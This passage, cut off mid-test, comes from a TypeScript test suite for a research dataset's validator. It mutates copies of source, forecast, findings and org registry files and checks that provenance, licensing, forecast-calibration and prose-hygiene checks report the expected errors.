  test('Pass 4bq (P9.06): hard-fails on <16 preregistered, missing forward horizon bucket, duplicate question_cluster_id, <2 resolved 0/1, degenerate band, pop-myth/Goldwater/advice prose, unlinked src-p906-*, Finding #100 bleed, and missing monograph', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p906-p4bq-'))
    try {
      copyRepoToTmp(tmp)

      // (a) Append unreferenced src-p906-* source
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const badSrc = {
        source_id: 'src-p906-orphan-test',
        source_kind: 'paper',
        title: 'Unreferenced P9.06 Test Source',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        canonical_url: 'https://api.openalex.org/works/W9999999906',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: 'c'.repeat(64).replace(/c$/, 'd'),
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSrc)}\n`, 'utf-8')

      // (a2) Append non-permissive full_markdown_snapshot src-p906-* row (rejected by Pass 1 schema allowlist)
      const badSnapSrc = {
        source_id: 'src-p906-bad-snap-test',
        source_kind: 'paper',
        title: 'Non-Permissive Snapshot P9.06 Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        canonical_url: 'https://api.openalex.org/works/W9999999916',
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved',
        storage_mode: 'full_markdown_snapshot',
        content_sha256: '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef',
        local_path: 'content/sources/open-cards/fake-p906.md',
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSnapSrc)}\n`, 'utf-8')

      // (b) Mutate forecasts.jsonl: drop 2036_2040_plus & enough preregistered rows (<16), duplicate cluster, degenerate band,
      //     drop resolved=1 outcomes (<2), inject pop-myth/Goldwater/forbidden-advice prose & quarantined #39163
      const fcstPath = join(tmp, 'data', 'audits', 'forecasts.jsonl')
      const fcstRows = readFileSync(fcstPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)

      const kept = fcstRows.filter((r) => {
        if (r.forecast_domain !== 'power_equilibria_and_coordination') return true
        if (r.horizon_bucket === '2036_2040_plus') return false
        if (r.forecast_id === 'fcst-pre-p9-nvidia-dc-share-70pct-2029') return false
        if (r.forecast_id === 'fcst-retro-p9-un-gdc-adoption-2024') return false
        if (r.forecast_id === 'fcst-retro-p9-mc-41336-openai-price-cut-2026') return false
        if (r.forecast_id === 'fcst-retro-p9-mc-41343-nvda-china-gpu-2026') return false
        return true
      })
      const r3dPreregs = kept.filter(
        (r) =>
          r.forecast_domain === 'power_equilibria_and_coordination' && r.forecaster_type === 'ai_research_preregistered'
      )
      if (r3dPreregs[0] && r3dPreregs[1]) {
        r3dPreregs[1].question_cluster_id = r3dPreregs[0].question_cluster_id
        r3dPreregs[0].probability_low_0_to_1 = r3dPreregs[0].probability_0_to_1
        r3dPreregs[0].rationale_and_anchor_summary =
          'Contains dopamine hit and psychopath investment advice and quarantined 39163 check.'
        r3dPreregs[0].source_id = 'src-p906-mc-39163-quarantined'
      }
      writeFileSync(fcstPath, `${kept.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // (c) Mutate Finding #100 with cross-phase source bleed
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findingRows = readFileSync(findPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const p906Find = findingRows.find((r) => r.step_id === 'P9.06')
      if (p906Find) {
        p906Find.source_ids = [
          ...(Array.isArray(p906Find.source_ids) ? (p906Find.source_ids as string[]) : []),
          'src-p905-taylor-jonker-1978'
        ]
      }
      writeFileSync(findPath, `${findingRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // (d) Remove monograph
      rmSync(join(tmp, 'content', 'evolutionary-dynamics', 'preregistered-power-equilibria-forecasts.md'), {
        force: true
      })

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bq P9.06 portfolio violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bq P9.06 horizon coverage violation: forward bucket "2036_2040_plus"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bq P9.06 cluster violation: duplicate'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bq P9.06 calibration balance violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bq P9.06 probability band violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bq anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bq Goldwater-Rule violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bq non-investment-advice violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bq P9.06 quarantined source violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bq zero-unreferenced src-p906-* linkage violation: "src-p906-orphan-test"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bq P9.06 storage_mode violation: "src-p906-orphan-test" has disallowed storage_mode="metadata_only"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bq P9.06 local_path violation: "src-p906-orphan-test"'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'schema' &&
            e.table === 'sources' &&
            e.message.includes(
              'storage_mode "full_markdown_snapshot" requires a permissive SPDX license; got "All-Rights-Reserved"'
            )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bq P9.06 source-isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bq P9.06 monograph lock violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 9 W1: Pass 3e resolves neuromodulatory_loops & niche_construction_equilibria FKs and rejects dangling loop-*/case-* IDs', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p9w1-p3e-'))
    try {
      copyRepoToTmp(tmp)
      const msPath = join(tmp, 'data', 'observations', 'milestones.jsonl')
      const origMs = readFileSync(msPath, 'utf-8').trimEnd()
      writeFileSync(
        msPath,
        `${[
          origMs,
          JSON.stringify({
            event_id: 'ms-p9w1-valid-loop',
            date: '2017-05-31',
            epoch_id: 'epoch-0-foundations',
            category: 'architecture',
            title: 'Valid neuromodulatory_loops FK test',
            summary: 'Verifies Pass 3e accepts canonical neuromodulatory_loops IDs.',
            linked_entity_ids: ['loop-hpa-cortisol-uncertainty-control'],
            source_id: 'src-p901-peters-2017'
          }),
          JSON.stringify({
            event_id: 'ms-p9w1-valid-case',
            date: '2020-02-14',
            epoch_id: 'epoch-1-scaling-laws',
            category: 'scaling_law',
            title: 'Valid niche_construction_equilibria FK test',
            summary: 'Verifies Pass 3e accepts canonical niche_construction_equilibria IDs.',
            linked_entity_ids: ['case-ostrom-polycentric-cpr-commons'],
            source_id: 'src-p903-ostrom-1990-governing'
          }),
          JSON.stringify({
            event_id: 'ms-p9w1-dangling-loop',
            date: '2017-05-31',
            epoch_id: 'epoch-0-foundations',
            category: 'architecture',
            title: 'Dangling neuromodulatory_loops FK test',
            summary: 'Verifies Pass 3e rejects dangling loop-* IDs.',
            linked_entity_ids: ['loop-nonexistent-drive'],
            source_id: 'src-p901-peters-2017'
          }),
          JSON.stringify({
            event_id: 'ms-p9w1-dangling-case',
            date: '2020-02-14',
            epoch_id: 'epoch-1-scaling-laws',
            category: 'scaling_law',
            title: 'Dangling niche_construction_equilibria FK test',
            summary: 'Verifies Pass 3e rejects dangling case-* IDs.',
            linked_entity_ids: ['case-nonexistent-equilibrium'],
            source_id: 'src-p903-ostrom-1990-governing'
          })
        ].join('\n')}\n`,
        'utf-8'
      )
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p9w1-valid-loop') &&
            e.message.includes('loop-hpa-cortisol-uncertainty-control')
        )
      ).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p9w1-valid-case') &&
            e.message.includes('case-ostrom-polycentric-cpr-commons')
        )
      ).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p9w1-dangling-loop') &&
            e.message.includes('loop-nonexistent-drive')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p9w1-dangling-case') &&
            e.message.includes('case-nonexistent-equilibrium')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 9 W1: 16 Ring 3D src-p9* milestones obey 5/5 epochs, SHA-verified sources, hygiene, zero Phase 3-8 bleed, and 7 Wave 1 orgs are referenced', () => {
    const readJsonl = (relPath: string): Record<string, unknown>[] =>
      readFileSync(join(REPO_ROOT, relPath), 'utf-8')
        .split(/\r?\n/)
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
    const readYamlIds = (relPath: string): Set<string> => {
      const rows = Bun.YAML.parse(readFileSync(join(REPO_ROOT, relPath), 'utf-8')) as { id: string }[]
      return new Set(rows.map((r) => r.id))
    }

    const milestones = readJsonl('data/observations/milestones.jsonl')
    const sources = readJsonl('data/observations/sources.jsonl')
    const sourceById = new Map(sources.map((s) => [String(s.source_id), s]))
    const p9Milestones = milestones.filter((m) => typeof m.source_id === 'string' && m.source_id.startsWith('src-p9'))

    expect(p9Milestones.length).toBe(16)
    expect(new Set(p9Milestones.map((m) => String(m.epoch_id))).size).toBe(5)

    const p4bqPopMythRe =
      /\btriune brain\b|\breptilian brain\b|\blizard brain\b|\bdopamine detox\b|\bdopamine hit\b|\bchemical imbalance\b|\bcuddle hormone\b|\blove hormone\b|\bpleasure molecule\b|\bhappy hormone\b|\balpha male\b|left[- ]brain\s*\/\s*right[- ]brain|\b10%\s+of\s+the\s+brain\b|\bphrenology\b/i
    const p4bqGoldwaterRe = /\bnarcissist(?:ic|ism)?\b|\bsociopath(?:ic|y)?\b|\bpsychopath(?:ic|y)?\b|\bbipolar\b/i
    const p4bqAdviceRe = /\binvestment advice\b/i

    const figureIds = readYamlIds('data/people/figures.yaml')
    const platformIds = readYamlIds('data/robotics/platforms.yaml')
    const embodiedIds = new Set(readJsonl('data/robotics/embodied-models.jsonl').map((r) => String(r.id)))
    const longWaveIds = readYamlIds('data/history/long-waves.yaml')
    const brainIds = readYamlIds('data/cognition/brain-subsystems.yaml')

    const referencedOrgs = new Set<string>()
    for (const m of p9Milestones) {
      const sid = String(m.source_id)
      const src = sourceById.get(sid)
      expect(src).toBeDefined()
      expect(typeof src?.content_sha256 === 'string' && /^[a-f0-9]{64}$/.test(src.content_sha256)).toBe(true)
      expect(['structured_digest_only', 'full_markdown_snapshot'].includes(String(src?.storage_mode))).toBe(true)
      expect(typeof src?.local_path === 'string' && src.local_path.length > 0).toBe(true)
      expect(existsSync(join(REPO_ROOT, String(src?.local_path)))).toBe(true)
      expect(['structured_digest_only', 'full_markdown_snapshot'].includes(String(src?.storage_mode))).toBe(true)
      expect(typeof src?.local_path === 'string' && src.local_path.length > 0).toBe(true)
      expect(existsSync(join(REPO_ROOT, String(src?.local_path)))).toBe(true)

      const prose = `${String(m.title ?? '')}\n${String(m.summary ?? '')}`
      expect(p4bqPopMythRe.test(prose)).toBe(false)
      expect(p4bqGoldwaterRe.test(prose)).toBe(false)
      expect(p4bqAdviceRe.test(prose)).toBe(false)

      const linked = Array.isArray(m.linked_entity_ids) ? (m.linked_entity_ids as string[]) : []
      expect(linked.length).toBeGreaterThanOrEqual(1)
      for (const eid of linked) {
        expect(figureIds.has(eid)).toBe(false)
        expect(platformIds.has(eid)).toBe(false)
        expect(embodiedIds.has(eid)).toBe(false)
        expect(RING2B_SPOF_NODE_IDS.has(eid)).toBe(false)
        expect(longWaveIds.has(eid)).toBe(false)
        expect(brainIds.has(eid)).toBe(false)
        referencedOrgs.add(eid)
      }
    }

    const cases = readJsonl('data/evolutionary-dynamics/niche-construction-equilibria.jsonl')
    for (const c of cases) {
      const orgs = Array.isArray(c.linked_org_ids) ? (c.linked_org_ids as string[]) : []
      for (const oid of orgs) referencedOrgs.add(oid)
    }

    const orgIds = readYamlIds('data/registries/orgs.yaml')
    expect(orgIds.size).toBeGreaterThanOrEqual(357)
    const wave1Orgs = ['linux-foundation', 'wikimedia-foundation', 'ietf', 'w3c', 'iaea', 'cern', 'arxiv']
    for (const oid of wave1Orgs) {
      expect(orgIds.has(oid)).toBe(true)
      expect(referencedOrgs.has(oid)).toBe(true)
    }
  })

  test('Pass 4br (Phase 9 W4): hard-fails on Wave 1 spine/steward/milestone regressions, catalog/index/P9.06 handoff violations, mechanism downgrade, blocker bleed/WAF, synthetic src-p901 SHA + metadata_only + hub URL, unallowlisted null SHA, and missing OpenAlex citation', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4br-neg-'))
    try {
      copyRepoToTmp(tmp)

      // Guard 1: empty modern institutional linked_org_ids, drop wikimedia-foundation, bleed key_figures ID into Ring 3D milestone
      const eqPath = join(tmp, 'data', 'evolutionary-dynamics', 'niche-construction-equilibria.jsonl')
      const eqRows = readFileSync(eqPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          if (r.case_id === 'case-linux-kernel-copyleft-peer-production') {
            return { ...r, linked_org_ids: [] }
          }
          return r
        })
      writeFileSync(eqPath, `${eqRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const orgsPath = join(tmp, 'data', 'registries', 'orgs.yaml')
      const orgsYaml = readFileSync(orgsPath, 'utf-8').replace(/^- id: wikimedia-foundation\n(?: {2}.*\n)+/m, '')
      writeFileSync(orgsPath, orgsYaml, 'utf-8')

      const msPath = join(tmp, 'data', 'observations', 'milestones.jsonl')
      let msMutated = false
      const msRows = readFileSync(msPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          if (typeof r.source_id === 'string' && r.source_id.startsWith('src-p9')) {
            if (!msMutated) {
              msMutated = true
              return { ...r, linked_entity_ids: ['sam-altman'] }
            }
          }
          return r
        })
      writeFileSync(msPath, `${msRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Guard 2: strip catalog anchor, drop phase9-coverage-inventory.md link in README, inject stale Wave 4 handoff into P9.06
      const catPath = join(tmp, 'content', 'evolutionary-dynamics', 'neuromodulatory-loops-and-equilibria-catalog.md')
      writeFileSync(
        catPath,
        readFileSync(catPath, 'utf-8').replaceAll('{#case-ostrom-polycentric-cpr-commons}', ''),
        'utf-8'
      )
      const evolReadmePath = join(tmp, 'content', 'evolutionary-dynamics', 'README.md')
      writeFileSync(
        evolReadmePath,
        readFileSync(evolReadmePath, 'utf-8').replaceAll(
          '../audits/phase9-coverage-inventory.md',
          './missing-inventory.md'
        ),
        'utf-8'
      )
      const p906Path = join(tmp, 'content', 'evolutionary-dynamics', 'preregistered-power-equilibria-forecasts.md')
      writeFileSync(p906Path, `${readFileSync(p906Path, 'utf-8')}\n\n## Handoff to Convergence Wave 4\n`, 'utf-8')

      // Guard 3: inject src-p901-* onto blk/capex-depreciation-patience, downgrade mechanism, inject WAF-403 onto blk/liability-insurability-trust
      const mechPath = join(tmp, 'data', 'synthesis', 'mechanisms.yaml')
      writeFileSync(
        mechPath,
        readFileSync(mechPath, 'utf-8').replace(
          /(- id: mech-performative-niche-construction-power-ess[\s\S]*?empirical_status:\s*)empirically_observed/,
          '$1structural_hypothesis'
        ),
        'utf-8'
      )
      const blkPath = join(tmp, 'data', 'registries', 'blockers.yaml')
      const blkYaml = readFileSync(blkPath, 'utf-8')
        .replace(/(id: blk\/liability-insurability-trust[\s\S]*?source_ids:\n)/, '$1    - src-p906-ca-sb53-2025\n')
        .replace(/(id: blk\/capex-depreciation-patience[\s\S]*?source_ids:\n)/, '$1    - src-p901-peters-2017\n')
      writeFileSync(blkPath, blkYaml, 'utf-8')

      // Guard 4 & 5: synthetic JSON SHA + metadata_only + /PRESS/ hub URL on src-p901-*, unallowlisted null SHA on src-p901-*, null citation on src-p905-* paper
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      let p901Mutated = 0
      let p905Mutated = false
      const srcRows = readFileSync(srcPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          if (typeof r.source_id === 'string' && r.source_id.startsWith('src-p901-')) {
            if (p901Mutated === 0) {
              p901Mutated += 1
              const nextUrl = 'https://example.org/PRESS/'
              const syntheticHash = createHash('sha256')
                .update(
                  JSON.stringify({
                    canonical_url: nextUrl,
                    source_kind: r.source_kind,
                    title: r.title,
                    authors_or_org: r.authors_or_org,
                    published_at: r.published_at
                  })
                )
                .digest('hex')
              return { ...r, canonical_url: nextUrl, content_sha256: syntheticHash, storage_mode: 'metadata_only' }
            }
            if (p901Mutated === 1) {
              p901Mutated += 1
              return { ...r, content_sha256: null }
            }
          }
          if (
            !p905Mutated &&
            typeof r.source_id === 'string' &&
            r.source_id.startsWith('src-p905-') &&
            r.source_kind === 'paper'
          ) {
            p905Mutated = true
            return { ...r, citation_count: null }
          }
          return r
        })
      writeFileSync(srcPath, `${srcRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4br Wave 1 spine violation: modern institutional case') &&
            e.message.includes('case-linux-kernel-copyleft-peer-production')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4br Wave 1 steward org violation: missing org "wikimedia-foundation"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4br Wave 1 milestones isolation violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4br Wave 3 catalog anchor violation: missing "{#case-ostrom-polycentric-cpr-commons}"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4br Wave 3 index parity violation: README missing phase9-coverage-inventory.md link')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4br Wave 4 handoff violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4br Wave 3 mechanism violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4br Wave 3 blocker coupling violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4br Wave 3 blocker isolation violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4br Phase 9 provenance violation: bare-root canonical_url "https://example.org/PRESS/"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4br Phase 9 provenance violation: storage_mode="metadata_only"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4br Phase 9 zero-synthetic-JSON-SHA guard violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4br Phase 9 honest-null SHA violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4br Phase 9 honest-null citation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 9 Wave 4: CITATION.cff matches Croissant 0.9.0-phase9, active doc headers carry zero superseded Phase 8 banners, ATTRIBUTION.md is clean, and P9.06 clears Wave 4 handoff', () => {
    const cff = readFileSync(join(REPO_ROOT, 'CITATION.cff'), 'utf-8')
    const versionMatch = cff.match(/^version:\s*"([^"]+)"/m)
    expect(versionMatch).not.toBeNull()
    const cffVersion = versionMatch?.[1] ?? ''
    expect(cffVersion).toBe(buildCroissantMetadata([]).version)

    const staleBanners = [
      '82,519',
      '57/59 populated',
      '0.8.0-phase8',
      '2,613',
      '`70` SQL views / `71` JSON exports',
      '`115` repo-wide'
    ]
    const headerDocs = [
      'README.md',
      'SPEC.md',
      'content/models/README.md',
      'content/macro/README.md',
      'content/macro/supply-chain-country-geography.md',
      'content/robotics/README.md',
      'content/robotics/comparative-labor-and-robot-density.md',
      'content/people/README.md',
      'content/cognition/README.md',
      'content/evolutionary-dynamics/README.md'
    ]
    for (const relPath of headerDocs) {
      const header = readFileSync(join(REPO_ROOT, relPath), 'utf-8').split('\n').slice(0, 12).join('\n')
      for (const banner of staleBanners) {
        expect(header.includes(banner), `${relPath} header contains stale Phase 8 banner "${banner}"`).toBe(false)
      }
    }

    const attrib = readFileSync(join(REPO_ROOT, 'ATTRIBUTION.md'), 'utf-8')
    expect(attrib).toContain('Paper XII Finding `#97`')
    expect(attrib.includes('local_path: null pending Wave 2')).toBe(false)
    expect(attrib.includes('metadata_only')).toBe(false)

    const p906 = readFileSync(
      join(REPO_ROOT, 'content/evolutionary-dynamics/preregistered-power-equilibria-forecasts.md'),
      'utf-8'
    )
    expect(p906.includes('Handoff to Convergence Wave 4')).toBe(false)
    expect(p906.includes('Immediate Next Gate — Convergence Wave 4')).toBe(false)
  })

  test('Phase 9 Red-Team R1 (D2/D3/D4): uniform GFM table pipes across all 8 Ring 3D docs, Delaware DOJ Oct 2025 OpenAI PBC primary attribution, SB 53 Finding #100 retention, dup_urls === 4, and Metaculus #6728 open-source (public-weight) qualifier', () => {
    const ring3dDocs = [
      'content/evolutionary-dynamics/README.md',
      'content/evolutionary-dynamics/neuromodulatory-loops-and-equilibria-catalog.md',
      'content/evolutionary-dynamics/conserved-neuromodulatory-drive-loops.md',
      'content/evolutionary-dynamics/performative-niche-construction-framework.md',
      'content/evolutionary-dynamics/power-ess-vs-cooperative-equilibria.md',
      'content/evolutionary-dynamics/structural-non-moralism-frontier-ai-capital.md',
      'content/evolutionary-dynamics/replicator-dynamics-and-niche-lock-in.md',
      'content/evolutionary-dynamics/preregistered-power-equilibria-forecasts.md'
    ]
    const countUnescapedPipes = (line: string): number => line.replace(/\\\|/g, '').split('|').length - 1
    for (const relPath of ring3dDocs) {
      const lines = readFileSync(join(REPO_ROOT, relPath), 'utf-8').split(/\r?\n/)
      let inFence = false
      let tableHeaderPipes: number | null = null
      let tableStartLine = 0
      for (let i = 0; i < lines.length; i += 1) {
        const line = lines[i] ?? ''
        const trimmed = line.trimStart()
        if (trimmed.startsWith('```')) {
          inFence = !inFence
          tableHeaderPipes = null
          continue
        }
        if (inFence) continue
        if (trimmed.startsWith('|')) {
          const pipes = countUnescapedPipes(trimmed)
          if (tableHeaderPipes === null) {
            tableHeaderPipes = pipes
            tableStartLine = i + 1
          } else {
            expect(
              pipes,
              `${relPath}:${i + 1} GFM table pipe mismatch (got ${pipes}, expected ${tableHeaderPipes} from header L${tableStartLine})`
            ).toBe(tableHeaderPipes)
          }
        } else {
          tableHeaderPipes = null
        }
      }
    }

    const readJsonl = (relPath: string): Record<string, unknown>[] =>
      readFileSync(join(REPO_ROOT, relPath), 'utf-8')
        .split(/\r?\n/)
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)

    const sources = readJsonl('data/observations/sources.jsonl')
    const urlCounts = new Map<string, number>()
    for (const s of sources) {
      if (typeof s.canonical_url === 'string') {
        urlCounts.set(s.canonical_url, (urlCounts.get(s.canonical_url) ?? 0) + 1)
      }
    }
    const dupUrlCount = [...urlCounts.values()].filter((n) => n > 1).length
    expect(dupUrlCount).toBe(4)

    const deAg = sources.find((s) => s.source_id === 'src-p906-de-ag-openai-pbc-2025')
    expect(deAg).toBeDefined()
    expect(String(deAg?.canonical_url ?? '')).toContain('news.delaware.gov')
    expect(typeof deAg?.content_sha256 === 'string' && /^[a-f0-9]{64}$/.test(deAg.content_sha256)).toBe(true)

    const forecasts = readJsonl('data/audits/forecasts.jsonl')
    const openaiRetro = forecasts.find((f) => f.forecast_id === 'fcst-retro-p9-openai-nonprofit-hold-2025')
    expect(openaiRetro?.source_id).toBe('src-p906-de-ag-openai-pbc-2025')
    expect(openaiRetro?.source_id).not.toBe('src-p906-ca-sb53-2025')

    const findings = readJsonl('data/synthesis/findings.jsonl')
    const finding100 = findings.find((f) => f.step_id === 'P9.06')
    const f100Sources = Array.isArray(finding100?.source_ids) ? (finding100.source_ids as string[]) : []
    expect(f100Sources.includes('src-p906-ca-sb53-2025')).toBe(true)
    expect(f100Sources.includes('src-p906-de-ag-openai-pbc-2025')).toBe(true)

    const sb53Digest = readFileSync(join(REPO_ROOT, 'content/sources/digests/p906-ca-sb53-2025.md'), 'utf-8')
    expect(sb53Digest).toContain('**Total Linked Rows**: `1`')
    const deAgDigest = readFileSync(join(REPO_ROOT, 'content/sources/digests/p906-de-ag-openai-pbc-2025.md'), 'utf-8')
    expect(deAgDigest).toContain('**Total Linked Rows**: `2`')

    for (const fid of ['fcst-pre-p9-ow-imo-gold-2030', 'fcst-mc-6728-oss-imo-gold-2030'] as const) {
      const row = forecasts.find((f) => f.forecast_id === fid)
      const qText = String(row?.question_text ?? '').toLowerCase()
      const thresh = String(row?.resolution_threshold ?? '').toLowerCase()
      const crit = String(row?.resolution_criteria_summary ?? '').toLowerCase()
      expect(qText.includes('open-source') && qText.includes('public-weight')).toBe(true)
      expect(thresh.includes('open-source') && thresh.includes('public-weight')).toBe(true)
      expect(crit.includes('open-source') || crit.includes('public')).toBe(true)
    }

    const p906Doc = readFileSync(
      join(REPO_ROOT, 'content/evolutionary-dynamics/preregistered-power-equilibria-forecasts.md'),
      'utf-8'
    )
    const imoLine = p906Doc.split(/\r?\n/).find((l) => l.includes('fcst-pre-p9-ow-imo-gold-2030')) ?? ''
    expect(imoLine.toLowerCase().includes('open-source') && imoLine.toLowerCase().includes('public-weight')).toBe(true)

    const mc6728Digest = readFileSync(join(REPO_ROOT, 'content/sources/digests/p906-mc-6728-oss-imo-gold.md'), 'utf-8')
    expect(
      mc6728Digest.toLowerCase().includes('open-source') && mc6728Digest.toLowerCase().includes('public-weight')
    ).toBe(true)
  })

  test('Phase 9 Red-Team R2 (D2/D3): validator Pass 4bl-4br parity locks all 6 mutant classes and P9.06 discloses #41336/#41343 horizon sensitivity', () => {
    const p906Doc = readFileSync(
      join(REPO_ROOT, 'content/evolutionary-dynamics/preregistered-power-equilibria-forecasts.md'),
      'utf-8'
    )
    for (const token of ['2026-02-28', '2026-03-10', '0.289583', '0.170500', '0.343667', '0.383547', '0.230917']) {
      expect(p906Doc.includes(token), `P9.06 missing horizon sensitivity token "${token}"`).toBe(true)
    }

    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p9-r2-d2-'))
    try {
      copyRepoToTmp(tmp)
      const advicePhrase = ['investment', 'advice'].join(' ')
      const readJsonl = (rel: string): Record<string, unknown>[] =>
        readFileSync(join(tmp, rel), 'utf-8')
          .split(/\r?\n/)
          .filter((l) => l.trim().length > 0)
          .map((l) => JSON.parse(l) as Record<string, unknown>)
      const writeJsonl = (rel: string, rows: readonly Record<string, unknown>[]): void =>
        writeFileSync(join(tmp, rel), `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // M1 (degenerate Metaculus band), M2 (null external cluster), M4 (non-allowlisted null Metaculus band)
      const fcstRows = readJsonl('data/audits/forecasts.jsonl')
      const m1 = fcstRows.find((r) => r.forecast_id === 'fcst-mc-45465-ow-cyber-2027')
      if (m1) {
        m1.probability_low_0_to_1 = 0.85
        m1.probability_0_to_1 = 0.85
        m1.probability_high_0_to_1 = 0.85
      }
      const m2 = fcstRows.find((r) => r.forecast_id === 'fcst-retro-p9-un-gdc-adoption-2024')
      if (m2) {
        m2.question_cluster_id = null
      }
      const m4 = fcstRows.find((r) => r.forecast_id === 'fcst-mc-38597-us-gov-veto-2027')
      if (m4) {
        m4.probability_low_0_to_1 = null
        m4.probability_high_0_to_1 = null
      }
      writeJsonl('data/audits/forecasts.jsonl', fcstRows)

      // M6/M9 (Pass 4bl: dopamine hit, alpha male, plus Goldwater, advice & bash-$ inside popular_myth_corrected)
      const loopsPath = join(tmp, 'data/evolutionary-dynamics/neuromodulatory-loops.yaml')
      const loopsRaw = Bun.YAML.parse(readFileSync(loopsPath, 'utf-8')) as Record<string, unknown>[]
      if (loopsRaw[0]) {
        loopsRaw[0].core_computational_role = `${String(loopsRaw[0].core_computational_role ?? '')} dopamine hit alpha male.`
        loopsRaw[0].popular_myth_corrected = `${String(loopsRaw[0].popular_myth_corrected ?? '')} Not a narcissist, not ${advicePhrase}, spent .5B.`
      }
      writeFileSync(loopsPath, JSON.stringify(loopsRaw, null, 2), 'utf-8')

      // M7 (Pass 4bn, 4bm, 4bo unified pop-neuro regex)
      const eqRows = readJsonl('data/evolutionary-dynamics/niche-construction-equilibria.jsonl')
      if (eqRows[0]) {
        eqRows[0].empirical_indicator_summary = `${String(eqRows[0].empirical_indicator_summary ?? '')} alpha male signal.`
      }
